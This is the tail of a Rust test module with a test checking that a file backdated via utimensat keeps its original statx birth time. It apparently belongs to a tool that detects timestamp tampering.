    /// statx gives a birth time where the file system keeps one; a file backdated with
    /// utimensat keeps its real birth time.
    #[test]
    fn birth_time() {
        let dir = std::env::current_dir().unwrap().join(format!("target/footholds-btime-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let p = dir.join("f");
        std::fs::write(&p, "x").unwrap();
        let Some((b, m)) = btime_mtime(&p) else {
            // this file system keeps no birth time: nothing to check here
            let _ = std::fs::remove_dir_all(&dir);
            return;
        };
        assert!((b - m).abs() < 5, "a new file: born when written ({b} {m})");
        let c = std::ffi::CString::new(p.to_string_lossy().as_bytes()).unwrap();
        let old = libc::timespec { tv_sec: m - 30 * 86_400, tv_nsec: 0 };
        // SAFETY: two timespecs (atime, mtime) for a NUL-terminated path.
        unsafe { libc::utimensat(libc::AT_FDCWD, c.as_ptr(), [old, old].as_ptr(), 0) };
        let (b2, m2) = btime_mtime(&p).unwrap();
        assert_eq!(b2, b, "utimensat doesn't move the birth time");
        assert!(b2 > m2 + 86_400);
        let _ = std::fs::remove_dir_all(&dir);
    }
}
